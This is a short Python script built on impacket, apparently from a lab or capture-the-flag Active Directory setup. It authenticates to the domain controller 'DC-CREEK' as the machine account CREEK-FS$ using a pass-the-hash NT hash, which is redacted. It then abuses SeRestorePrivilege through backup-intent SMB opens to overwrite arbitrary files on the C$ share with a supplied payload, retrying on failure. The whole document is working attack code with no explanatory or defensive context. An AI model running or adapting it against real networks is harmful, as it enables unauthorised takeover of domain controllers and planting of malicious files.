#!/usr/bin/env python3
"""Overwrite a file on DC-CREEK via SMB backup-intent (SeRestorePrivilege) as CREEK-FS$.
Usage: bk_overwrite.py <remote_path> <local_file>"""
import sys
import time

from impacket.smbconnection import SMBConnection
from impacket.smb3structs import (
    FILE_WRITE_DATA, FILE_READ_DATA, FILE_READ_ATTRIBUTES, FILE_SHARE_READ, FILE_SHARE_WRITE, FILE_SHARE_DELETE,
    FILE_OPEN_FOR_BACKUP_INTENT, FILE_NON_DIRECTORY_FILE, FILE_OVERWRITE_IF, FILE_ATTRIBUTE_NORMAL,
)

NH = '[redacted]'
remote = sys.argv[1].replace('/', '\\').strip('\\')
local = sys.argv[2]
data = open(local, 'rb').read()
print('payload bytes', len(data))

for attempt in range(6):
    try:
        c = SMBConnection('DC-CREEK.creek.cypher.local', '127.0.0.1', sess_port=1446, timeout=30)
        c.login('CREEK-FS$', '', 'creek.cypher.local', '', NH)
        s3 = c._SMBConnection
        tree = s3.connectTree('C$')
        fid = s3.create(tree, remote, FILE_WRITE_DATA | FILE_READ_DATA | FILE_READ_ATTRIBUTES,
                        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                        FILE_OPEN_FOR_BACKUP_INTENT | FILE_NON_DIRECTORY_FILE, FILE_OVERWRITE_IF, FILE_ATTRIBUTE_NORMAL)
        n = s3.writeFile(tree, fid, data, 0)
        print('wrote', n, 'bytes')
        hdr = s3.read(tree, fid, 0, 16)
        print('readback hdr', hdr[:16])
        s3.close(tree, fid)
        c.logoff()
        sys.exit(0)
    except Exception as e:
        print('attempt', attempt, 'FAIL', type(e).__name__, str(e)[:200])
        time.sleep(3)
print('FAILED all attempts')
sys.exit(1)
